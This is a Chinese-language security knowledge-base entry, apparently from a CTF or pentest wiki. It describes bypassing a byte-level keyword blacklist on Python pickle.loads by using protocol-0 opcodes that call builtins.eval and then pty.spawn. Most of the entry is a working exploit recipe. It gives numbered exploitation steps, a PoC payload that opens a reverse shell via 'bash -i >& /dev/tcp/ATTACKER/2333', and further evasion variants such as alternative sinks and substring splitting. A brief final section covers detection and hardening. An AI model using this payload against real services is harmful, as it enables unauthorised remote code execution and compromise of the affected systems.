---
id: web-python-deserialization-pickle-blacklist-eval-pty-spawn
title: pickle 字节黑名单禁 os/sys/system/popen：用协议 0 的 builtins.eval + pty.spawn 反弹 shell
type: scenario
domain: web
path: web/python/deserialization
technique: pickle-blacklist-eval-pty-spawn-bypass
tags:
- python
- pickle
- deserialization
- blacklist-bypass
- eval
- pty
- protocol-0
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1129
  verified_at: '2026-12-13T07:26:33+08:00'
  notes: 已通读原文并逐张核对22图；黑名单含x00 x1e system popen os sys posix，协议0 c__builtin__ eval加pty.spawn反弹与原文payload一致；已修正x00说明为二进制载荷
url: /docs/web/python/deserialization/web-python-deserialization-pickle-blacklist-eval-pty-spawn/
draft: false
kb_aliases:
- pickle 黑名单 eval 绕过
- pty.spawn 反弹 shell
- __builtin__ eval pickle
- 协议 0 pickle 绕过 \x00 黑名单
- baby_pickle
---

## 一句话结论

当 pickle 入口对原始字节做黑名单（本例禁 `\x00`、`\x1e`、`system`、`popen`、`os`、`sys`、`posix`）时，可以改用协议 0 的纯文本 opcode：GLOBAL 指向 `__builtin__ eval`（Python 3 通过 pickle 兼容映射落到 `builtins.eval`），REDUCE 让 eval 执行一段不含任何黑名单子串的字符串 `__import__("pty").spawn(['bash','-c',...])`，用 pty.spawn 打开反弹 shell，全程不出现 os/system/popen。

## 原理

- **黑名单是字节级字面量匹配**：`for word in BlackList: if word in opcode` 只检查载荷里是否出现这些子串。禁 `\x00` 实际上是想封死协议 2+ 的二进制载荷（BININT 等整数编码普遍带 `\x00` 字节），但协议 0 的文本 opcode（`c` GLOBAL、`S` STRING、`t` TUPLE、`R` REDUCE、`.` STOP）完全不使用 `\x00`。
- **GLOBAL 的模块解析走 import**：`c__builtin__\neval\n` 表示 find_class("__builtin__", "eval")。Python 3 的 pickle 为兼容旧数据，在 `_compat_pickle.IMPORT_MAPPING` 中把 `__builtin__` 映射到 `builtins`，因此协议 0/1/2 的旧名字仍能取到 py3 的 `eval`——`eval` 本身不在黑名单。
- **REDUCE 调用 eval**：栈上压入字符串参数（`S'...'` + `t` 组元组）后 `R` 执行 `eval(payload_str)`；字符串内容为 `__import__("pty").spawn(['bash','-c','bash -i >& /dev/tcp/IP/PORT 0>&1'])`，其中不含 `os`、`sys`、`system`、`popen`、`posix` 任何子串。
- **pty.spawn 提供交互 shell**：`pty.spawn(argv)` 用伪终端执行命令并接管当前进程的 stdin/stdout，反弹 shell 因此可交互；它属于标准库 pty 模块，不需要 subprocess/os.system 这些被禁的落地函数。
- 本质：黑名单只覆盖“已知危险名字”，而解释器/标准库中存在大量未被列举的可执行入口（eval/exec、pty、pydoc、webbrowser 等），且序列化格式本身有可绕过的编码变体。

## 触发条件

- 应用对用户可控字节调用 `pickle.loads`（或 `Unpickler.load`），并在加载前做上述字节/关键字黑名单。
- 运行环境为 Python 3 但接受老协议（默认兼容 `__builtin__` 映射；纯 Python 3 环境下协议 0 仍可解析）。
- 进程保留可交互 stdin/stdout（如网络服务 / nc），便于 pty.spawn 反弹。
- 出网不受限或可用其它外带方式。

## 利用步骤

1. 确认 pickle 入口、黑名单词表与编码方式（base64/hex/raw）。
2. 用协议 0 手工构造载荷（或先让 pickle.dumps 生成再确认无 `\x00`/`\x1e`）：
   `c__builtin__\neval\n(S'__import__("pty").spawn([...])'\ntR.`
3. base64 编码后提交；`pickle.loads` 解析 GLOBAL 取到 builtins.eval，REDUCE 执行字符串，pty.spawn 启动反弹 shell。
4. 若 `__builtin__` 映射不可用，改 `cbuiltins\neval\n`（协议 0 同样可写），或换 `exec` 及未被禁的其它 callable。
5. 若字符串中不可避免出现被禁子串（如路径含 os），用 `chr()` 拼接或 `getattr(__import__('p'+'ty'),...)` 拆分子串。

## PoC

```python
import base64, pickle, pickletools

opcode = b'''c__builtin__
eval
(S'__import__("pty").spawn([\\'bash\\',\\'-c\\',\\'bash -i >& /dev/tcp/ATTACKER/2333 0>&1\\'])'
tR.
'''
pickletools.dis(opcode)          # 确认 GLOBAL __builtin__ eval + REDUCE
print(base64.b64encode(opcode).decode())
```

```text
# 目标端 base64 解码后 pickle.loads(opcode)
# → eval("__import__('pty').spawn(['bash','-c','bash -i >& /dev/tcp/ATTACKER/2333 0>&1'])")
# → 反弹 shell 到 ATTACKER
```

## 变体与关联

- 其它未被列名的执行入口：`builtins.exec`、`pydoc.pipepager`、`webbrowser.open`、`platform` 相关函数、`ctypes`；与 [[web-python-deserialization-pickle-pydoc-pipepager-short-blacklist-bypass]] 属同一“黑名单覆盖不足”思路的不同 sink。
- 编码变体：协议 0 文本 opcode 绕过 `\x00` 黑名单；若 `\x1e` 被禁，避免使用对应记录分隔语义即可；也可用 `pickletools` 手工拼 GLOBAL/STRING/REDUCE。
- 兼容映射变体：`__builtin__`→`builtins`（py3）、`copy_reg`→`copyreg`、`exceptions`→`builtins` 等旧模块名在协议 ≤2 下可用。
- 关联：[[web-python-deserialization-pickle-blacklist-miss-subprocess-run-opcode]]（漏掉 subprocess 的手写 opcode 绕过）、[[web-python-deserialization-pickle-builtins-open-read-write-echo-bypass]]（builtins 文件读写回显）。
- 边界：若服务改用 `RestrictedUnpickler` 按类/函数白名单校验 `find_class`，GLOBAL 到 eval 会被拒绝；若禁用 eval/exec 且过滤所有可读 stdin 的模块，需要另找 sink。

## 检测与防御

- 检测：审计 pickle 加载前的黑名单是否为字节/关键字级；对载荷中出现 `c__builtin__`、`cbuiltins`、`eval`、`exec`、`pty` 等 GLOBAL 组合告警；监控反序列化请求后出现的外连/反弹 shell 行为。
- 修复：不要反序列化不可信 pickle；必须使用时用 `RestrictedUnpickler.find_class` 按“具体类”白名单（而不是关键字黑名单）校验，并禁用 eval/exec/pty 等 callable；用 HMAC 签名保护序列化数据。
- 加固：反序列化进程运行在无网络、低权限、无 tty 的沙箱；异常与日志不回显载荷内容。
